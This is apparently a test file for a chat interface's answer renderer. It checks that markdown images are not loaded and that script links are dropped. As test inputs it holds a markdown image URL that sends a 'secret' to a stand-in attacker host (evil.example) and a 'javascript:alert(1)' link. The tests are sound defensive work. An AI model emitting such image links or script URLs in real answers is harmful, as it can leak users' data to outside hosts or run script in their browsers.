// Runs the real component through Vite, so no extra test dependency is needed: npm test
import assert from "node:assert/strict";
import { after, before, test } from "node:test";
import { createServer } from "vite";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";

let vite, ui;
before(async () => {
  vite = await createServer({ server: { middlewareMode: true, hmr: false, ws: false }, appType: "custom", logLevel: "error",
    optimizeDeps: { noDiscovery: true } });
  ui = await vite.ssrLoadModule("/src/components.tsx");
});
after(() => vite.close());

const render = (text) => renderToStaticMarkup(createElement(ui.Answer, {
  turn: { role: "assistant", text, steps: [], citations: [], usage: null, cost_usd: null, seconds: null, stop: null },
  onCite: () => {},
}));

test("images in an answer are never loaded", () => {
  const html = render("Hi ![chart](https://evil.example/p?d=secret) and ![y][r]\n\n[r]: https://evil.example/q");
  assert.doesNotMatch(html, /<img|<link|evil\.example/);
  assert.match(html, /image not shown: chart/);
});

test("script links are dropped; web links and citations still work", () => {
  const html = render("[x](javascript:alert(1)) [site](https://example.com) 5 days [a (b).md#2].");
  assert.doesNotMatch(html, /javascript:/);
  assert.match(html, /href="https:\/\/example\.com"/);
  assert.match(html, /title="a \(b\)\.md #2"/);
});
